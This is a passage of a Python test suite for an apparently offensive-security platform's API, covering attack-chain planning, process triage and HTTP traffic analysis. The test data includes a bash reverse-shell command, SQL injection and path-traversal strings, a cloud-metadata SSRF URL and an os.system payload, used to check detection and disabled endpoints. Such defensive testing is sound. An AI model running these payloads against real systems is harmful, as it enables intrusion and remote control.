        "goal": "Enumerate and exploit web application vulnerabilities on Apache PHP backend with MySQL database",
        "target": "https://shop.target.corp"
    })
    assert web_resp.status_code == 200
    web_data = web_resp.json()
    assert web_data["target_type"] == "web_server"
    assert web_data["complexity_score"] >= 40
    assert "risk_level" in web_data
    assert web_data["risk_level"]["level"] in ("LOW", "MEDIUM", "HIGH", "CRITICAL")
    assert "mitre_techniques" in web_data
    assert any(m["id"] == "T1190" for m in web_data["mitre_techniques"])
    assert "tools" in web_data
    assert any(t in web_data["tools"] for t in ("nmap", "sqlmap", "whatweb", "nuclei", "gobuster"))

    # 2. Windows AD profiling
    win_resp = auth_client.post("/api/v1/decision/profile", json={
        "goal": "Assess Windows Active Directory Domain Controller for Kerberos roasting and SMB access",
        "target": "10.10.10.150"
    })
    assert win_resp.status_code == 200
    win_data = win_resp.json()
    assert win_data["target_type"] == "windows_host"
    assert any(m["id"] in ("T1021.002", "T1558", "T1003") for m in win_data["mitre_techniques"])

    # 3. Direct recommendations endpoint
    rec_resp = auth_client.post("/api/v1/decision/recommendations", json={
        "goal": "Test REST API endpoints with JWT tokens",
        "target": "https://api.lab/v1"
    })
    assert rec_resp.status_code == 200
    rec_data = rec_resp.json()
    assert rec_data["target_type"] == "api"

    # 4. Complexity scoring endpoint
    comp_resp = auth_client.post("/api/v1/decision/complexity", json={
        "goal": "Buffer overflow ROP chain custom shellcode exploit with privilege escalation to root"
    })
    assert comp_resp.status_code == 200
    assert comp_resp.json()["complexity_score"] >= 75


def test_decision_pro_engine_endpoints(auth_client):
    """Verify Tool 10 (AI Decision Engine Pro): detect-tech, signatures, optimize-params, presets, build-chain, profile-from-scan."""
    # 1. Tech detection
    detect_resp = auth_client.post("/api/v1/decision/detect-tech", json={
        "text": "Server: nginx/1.18.0\nX-Powered-By: PHP/8.1.2\nSet-Cookie: PHPSESSID=abc"
    })
    assert detect_resp.status_code == 200
    tech_names = [t["name"] for t in detect_resp.json()["technologies"]]
    assert "Nginx" in tech_names
    assert "PHP" in tech_names

    # 2. Tech signatures
    sig_resp = auth_client.get("/api/v1/decision/tech-signatures")
    assert sig_resp.status_code == 200
    sigs = sig_resp.json()["signatures"]
    assert len(sigs) >= 29
    assert any(s["name"] == "WordPress" for s in sigs)

    # 3. Parameter optimization
    opt_resp = auth_client.post("/api/v1/decision/optimize-params", json={
        "tool": "nmap",
        "target_type": "web_server"
    })
    assert opt_resp.status_code == 200
    opt_params = opt_resp.json()["optimized_params"]
    assert "-p 80,443" in opt_params or "-sV" in opt_params

    # 4. Parameter presets
    presets_resp = auth_client.get("/api/v1/decision/param-presets")
    assert presets_resp.status_code == 200
    presets = presets_resp.json()["presets"]
    assert "nmap" in presets
    assert "sqlmap" in presets

    # 5. Attack chain builder
    chain_resp = auth_client.post("/api/v1/decision/build-chain", json={
        "target_type": "web_server"
    })
    assert chain_resp.status_code == 200
    chain = chain_resp.json()["chain"]
    assert len(chain) >= 4
    for step in chain:
        assert "phase" in step
        assert "tool" in step
        assert "step_probability" in step
        assert "cumulative_probability" in step

    # 6. Profile from scan
    scan_resp = auth_client.post("/api/v1/decision/profile-from-scan", json={
        "scan_output": "80/tcp open http Apache httpd 2.4.41\n443/tcp open ssl/http\n3306/tcp open mysql",
        "target": "10.10.10.20"
    })
    assert scan_resp.status_code == 200
    scan_prof = scan_resp.json()["profile"]
    assert scan_prof["classified_type"] in ("web_server", "database")
    assert scan_prof["technology_count"] >= 1


def test_decision_evaluate_and_export_endpoints(auth_client):
    """Verify Tool 10 (AI Decision Engine): /decision/evaluate and /decision/export."""
    # 1. Holistic evaluate endpoint
    eval_resp = auth_client.post("/api/v1/decision/evaluate", json={
        "goal": "Enumerate web services and databases",
        "target": "10.10.10.25",
        "scan_output": "80/tcp open http Apache 2.4\n3306/tcp open mysql"
    })
    assert eval_resp.status_code == 200
    eval_data = eval_resp.json()
    assert eval_data["target_type"] in ("web_server", "database")
    assert "risk_level" in eval_data
    assert "mitre_techniques" in eval_data
    assert "tools" in eval_data
    assert len(eval_data["detected_technologies"]) >= 1

    # 2. Markdown export
    sample_profile = {
        "target": "10.10.10.150",
        "goal": "Assess Windows Domain Controller",
        "target_type": "windows_host",
        "target_type_label": "Windows Active Directory Host",
        "complexity_score": 85,
        "risk_level": {
            "level": "CRITICAL",
            "score": 85,
            "impact": "High likelihood of root compromise, remote code execution, or complete domain takeover."
        },
        "strategy": "Port scan → SMB enum → Kerberos attack → Credential dumping → Lateral movement",
        "tools": ["nmap", "hydra", "netexec"],
        "tool_details": [
            {"name": "nmap", "effectiveness": 70},
            {"name": "hydra", "effectiveness": 50},
            {"name": "netexec", "effectiveness": 80}
        ],
        "attack_chain": [
            {"phase": "Port Scan", "tool": "nmap", "description": "Enumerate Windows ports"},
            {"phase": "Credential Access", "tool": "hydra", "description": "Brute-force SMB creds"}
        ],
        "mitre_techniques": [
            {"id": "T1021.002", "tactic": "Lateral Movement", "name": "SMB/Windows Admin Shares", "desc": "Moving across network using SMB"},
            {"id": "T1558", "tactic": "Credential Access", "name": "Steal or Forge Kerberos Tickets", "desc": "Kerberoasting and ticket attacks"}
        ],
        "detected_technologies": [
            {"name": "SMB", "category": "windows"},
            {"name": "Kerberos", "category": "windows"}
        ]
    }

    md_resp = auth_client.post("/api/v1/decision/export?format=markdown", json={
        "profile": sample_profile,
        "format": "markdown"
    })
    assert md_resp.status_code == 200
    assert "text/markdown" in md_resp.headers.get("content-type", "")
    assert "# AI Decision Engine: Strategic Assessment & Attack Playbook" in md_resp.text
    assert "10.10.10.150" in md_resp.text
    assert "Windows Active Directory Host" in md_resp.text
    assert "CRITICAL" in md_resp.text
    assert "T1021.002" in md_resp.text
    assert "T1558" in md_resp.text

    # 3. JSON export
    json_resp = auth_client.post("/api/v1/decision/export?format=json", json={
        "profile": sample_profile,
        "format": "json"
    })
    assert json_resp.status_code == 200
    json_data = json_resp.json()
    assert json_data["status"] == "success"
    assert json_data["report"]["target"] == "10.10.10.150"
    assert json_data["report"]["target_type"] == "windows_host"


def test_process_manager_ai_triage_endpoint(auth_client):
    """Verify Tool 11 (Process Manager): /processes/ai-triage across system, security, and suspicious processes."""
    # 1. System core daemon triage
    sys_resp = auth_client.post("/api/v1/processes/ai-triage", json={
        "pid": 1,
        "name": "systemd",
        "command": "/sbin/init splash",
        "cpu_percent": 0.1,
        "memory_percent": 0.5
    })
    assert sys_resp.status_code == 200
    sys_data = sys_resp.json()
    assert sys_data["safe_to_kill"] is False
    assert "Core Operating System Service" in sys_data["category"]
    assert "CRITICAL" in sys_data["safe_kill_verdict"]

    # 2. Security / Offensive tool triage
    sec_resp = auth_client.post("/api/v1/processes/ai-triage", json={
        "pid": 2045,
        "name": "nmap",
        "command": "nmap -sS -T4 -p- 10.10.10.50",
        "cpu_percent": 15.0,
        "memory_percent": 1.2
    })
    assert sec_resp.status_code == 200
    sec_data = sec_resp.json()
    assert sec_data["safe_to_kill"] is True
    assert sec_data["category"] == "Security / Offensive Tool"
    assert sec_data["tag"] == "security_tool"

    # 3. Suspicious reverse shell pattern triage
    susp_resp = auth_client.post("/api/v1/processes/ai-triage", json={
        "pid": 9999,
        "name": "bash",
        "command": "/bin/bash -i >& /dev/tcp/10.10.14.5/4444 0>&1",
        "cpu_percent": 0.5,
        "memory_percent": 0.1
    })
    assert susp_resp.status_code == 200
    susp_data = susp_resp.json()
    assert susp_data["risk_level"] == "CRITICAL"
    assert "Suspicious" in susp_data["category"]
    assert susp_data["safe_to_kill"] is True

    # 4. Untrusted path execution triage
    path_resp = auth_client.post("/api/v1/processes/ai-triage", json={
        "pid": 7777,
        "name": "miner",
        "command": "/tmp/.hidden_script.sh",
        "cpu_percent": 85.0,
        "memory_percent": 4.0
    })
    assert path_resp.status_code == 200
    path_data = path_resp.json()
    assert path_data["risk_level"] == "HIGH"
    assert "Untrusted Path" in path_data["category"]


def test_process_manager_ai_scan_endpoint(auth_client):
    """Verify Tool 11 (Process Manager): /processes/ai-scan fleet anomaly and health rating."""
    resp = auth_client.get("/api/v1/processes/ai-scan")
    assert resp.status_code == 200
    data = resp.json()
    assert "fleet_health_score" in data
    assert 20 <= data["fleet_health_score"] <= 100
    assert "health_status" in data
    assert "total_processes_evaluated" in data
    assert "anomalies_count" in data
    assert "anomalies" in data
    assert isinstance(data["anomalies"], list)
    assert "category_distribution" in data


def test_process_manager_ai_query_endpoint(auth_client):
    """Verify Tool 11 (Process Manager): /processes/ai-query natural language search."""
    # 1. Query for Python / servers
    py_resp = auth_client.post("/api/v1/processes/ai-query", json={"query": "Find python web server"})
    assert py_resp.status_code == 200
    py_data = py_resp.json()
    assert "answer" in py_data
    assert "matching_processes" in py_data
    assert isinstance(py_data["matching_processes"], list)

    # 2. Query for high resource hogs
    res_resp = auth_client.post("/api/v1/processes/ai-query", json={"query": "What is using high CPU?"})
    assert res_resp.status_code == 200
    res_data = res_resp.json()
    assert "CPU" in res_data["answer"] or "Found" in res_data["answer"]


def test_process_manager_export_endpoint(auth_client):
    """Verify Tool 11 (Process Manager): /processes/export in Markdown and JSON formats."""
    # 1. Markdown export
    md_resp = auth_client.post("/api/v1/processes/export?format=markdown", json={"format": "markdown"})
    assert md_resp.status_code == 200
    assert "text/markdown" in md_resp.headers.get("content-type", "")
    assert "# System Process Security & Fleet Health Audit Report" in md_resp.text
    assert "Fleet Health Score" in md_resp.text
    assert "System Resource Telemetry" in md_resp.text

    # 2. JSON export
    json_resp = auth_client.post("/api/v1/processes/export?format=json", json={"format": "json"})
    assert json_resp.status_code == 200
    json_data = json_resp.json()
    assert json_data["status"] == "success"
    assert "report" in json_data
    assert "fleet_scan" in json_data["report"]
    assert "dashboard_metrics" in json_data["report"]


# ═══════════════════════════════════════════════════════════
# Tool 12: Strix Tools (Final Tool in Offensive Ops)
# ═══════════════════════════════════════════════════════════

def test_strix_status_endpoint(auth_client):
    """Verify Tool 12 (Strix Tools): /strix/status telemetry and AI engine readiness."""
    resp = auth_client.get("/api/v1/strix/status")
    assert resp.status_code == 200
    data = resp.json()
    assert data["status"] == "ready"
    assert data["proxy_online"] is True
    assert data["proxy_port"] == 48080
    assert "captured_requests" in data
    assert "sitemap_hosts" in data
    assert "todos_summary" in data
    assert "total_todos" in data
    assert "ai_engine" in data
    assert data["ai_engine"]["status"] == "operational"
    assert "traffic_vulnerability_triage" in data["ai_engine"]["capabilities"]
    assert "methodology_task_generation" in data["ai_engine"]["capabilities"]


def test_strix_proxy_ai_analyze_endpoint(auth_client):
    """Verify Tool 12 (Strix Tools): /strix/proxy/ai-analyze practical AI traffic triage."""
    # 1. Test token in query string & plaintext HTTP basic auth detection
    auth_leak_resp = auth_client.post("/api/v1/strix/proxy/ai-analyze", json={
        "request": {
            "method": "GET",
            "url": "http://api.insecure.corp/v1/users?token=super_secret_token_123",
            "headers": {"Authorization": "Basic dXNlcjpwYXNz"}
        }
    })
    assert auth_leak_resp.status_code == 200
    data = auth_leak_resp.json()
    assert data["risk_level"] in ("CRITICAL", "HIGH")
    cwes = [f["cwe"] for f in data["findings"]]
    assert "CWE-598" in cwes  # Sensitive param in URL
    assert "CWE-319" in cwes  # Plaintext Basic Auth

    # 2. Test SQL Injection & Path Traversal detection
    attack_resp = auth_client.post("/api/v1/strix/proxy/ai-analyze", json={
        "request": {
            "method": "POST",
            "url": "https://target.corp/login",
            "headers": {"Content-Type": "application/x-www-form-urlencoded"},
            "body": "username=admin' OR '1'='1&file=../../etc/passwd"
        }
    })
    assert attack_resp.status_code == 200
    atk_data = attack_resp.json()
    assert atk_data["risk_level"] in ("CRITICAL", "HIGH")
    atk_cwes = [f["cwe"] for f in atk_data["findings"]]
    assert "CWE-89" in atk_cwes  # SQL Injection
    assert "CWE-22" in atk_cwes  # Path Traversal

    # 3. Test Exposed AWS Key & Insecure CORS in Response
    leak_resp = auth_client.post("/api/v1/strix/proxy/ai-analyze", json={
        "request": {
            "method": "GET",
            "url": "https://target.corp/api/config"
        },
        "response": {
            "status_code": 200,
            "headers": {
                "Access-Control-Allow-Origin": "*",
                "Access-Control-Allow-Credentials": "true"
            },
            "body": '{"aws_access_key": "AKIAIOSFODNN7EXAMPLE", "secret": "confidential"}'
        }
    })
    assert leak_resp.status_code == 200
    leak_data = leak_resp.json()
    assert leak_data["risk_level"] == "CRITICAL"
    assert leak_data["risk_score"] >= 9.0
    leak_cwes = [f["cwe"] for f in leak_data["findings"]]
    assert "CWE-312" in leak_cwes  # Exposed AWS Key
    assert "CWE-942" in leak_cwes  # Wildcard CORS with Credentials

    # 4. Clean hardened HTTPS response
    clean_resp = auth_client.post("/api/v1/strix/proxy/ai-analyze", json={
        "request": {
            "method": "GET",
            "url": "https://secure.corp/health"
        },
        "response": {
            "status_code": 200,
            "headers": {
                "Content-Security-Policy": "default-src 'self'",
                "Strict-Transport-Security": "max-age=31536000",
                "X-Content-Type-Options": "nosniff",
                "X-Frame-Options": "DENY"
            },
            "body": '{"status": "ok"}'
        }
    })
    assert clean_resp.status_code == 200
    clean_data = clean_resp.json()
    assert clean_data["risk_level"] == "CLEAN"
    assert clean_data["risk_score"] == 0.0


def test_strix_todo_ai_generate_endpoint(auth_client):
    """Verify Tool 12 (Strix Tools): /strix/todo/ai-generate tactical task generator."""
    # 1. Web Application methodology generation
    web_resp = auth_client.post("/api/v1/strix/todo/ai-generate", json={
        "target_type": "web_application",
        "target_host": "staging.webapp.corp"
    })
    assert web_resp.status_code == 200
    web_data = web_resp.json()
    assert web_data["success"] is True
    assert web_data["tasks_created"] >= 5
    titles = [t["title"] for t in web_data["tasks"]]
    assert any("IDOR" in t or "Access Control" in t for t in titles)
    assert any("Authentication" in t for t in titles)
    assert any("staging.webapp.corp" in t for t in titles)

    # 2. Active Directory methodology generation
    ad_resp = auth_client.post("/api/v1/strix/todo/ai-generate", json={
        "target_type": "active_directory",
        "target_host": "CORP.LOCAL"
    })
    assert ad_resp.status_code == 200
    ad_data = ad_resp.json()
    assert ad_data["success"] is True
    ad_titles = [t["title"] for t in ad_data["tasks"]]
    assert any("Kerberoast" in t for t in ad_titles)
    assert any("BloodHound" in t for t in ad_titles)


def test_strix_export_endpoint(auth_client):
    """Verify Tool 12 (Strix Tools): /strix/export in Markdown and JSON formats."""
    # 1. Markdown export
    md_resp = auth_client.post("/api/v1/strix/export?format=markdown", json={"format": "markdown"})
    assert md_resp.status_code == 200
    assert "text/markdown" in md_resp.headers.get("content-type", "")
    assert "# Strix Tactical Engagement & HTTP Traffic Audit Report" in md_resp.text
    assert "Executive Telemetry Summary" in md_resp.text
    assert "Discovered Scope & Sitemap" in md_resp.text

    # 2. JSON export
    json_resp = auth_client.post("/api/v1/strix/export?format=json", json={"format": "json"})
    assert json_resp.status_code == 200
    json_data = json_resp.json()
    assert json_data["status"] == "success"
    assert json_data["format"] == "json"
    assert "report" in json_data
    assert "telemetry" in json_data["report"]
    assert "todos" in json_data["report"]


def test_strix_security_hardening_disabled_endpoints(auth_client):
    """Verify Tool 12 (Strix Tools): SSRF and RCE endpoints remain securely disabled with HTTP 410."""
    # SSRF endpoints
    send_resp = auth_client.post("/api/v1/strix/proxy/send-request", json={
        "method": "GET",
        "url": "http://169.254.169.254/latest/meta-data/"
    })
    assert send_resp.status_code == 410

    repeat_resp = auth_client.post("/api/v1/strix/proxy/repeat-request", json={
        "req_id": "dummy"
    })
    assert repeat_resp.status_code == 410

    # RCE Python execution endpoint
    py_resp = auth_client.post("/api/v1/strix/python/execute", json={
        "code": "import os; os.system('whoami')"
    })
    assert py_resp.status_code == 410











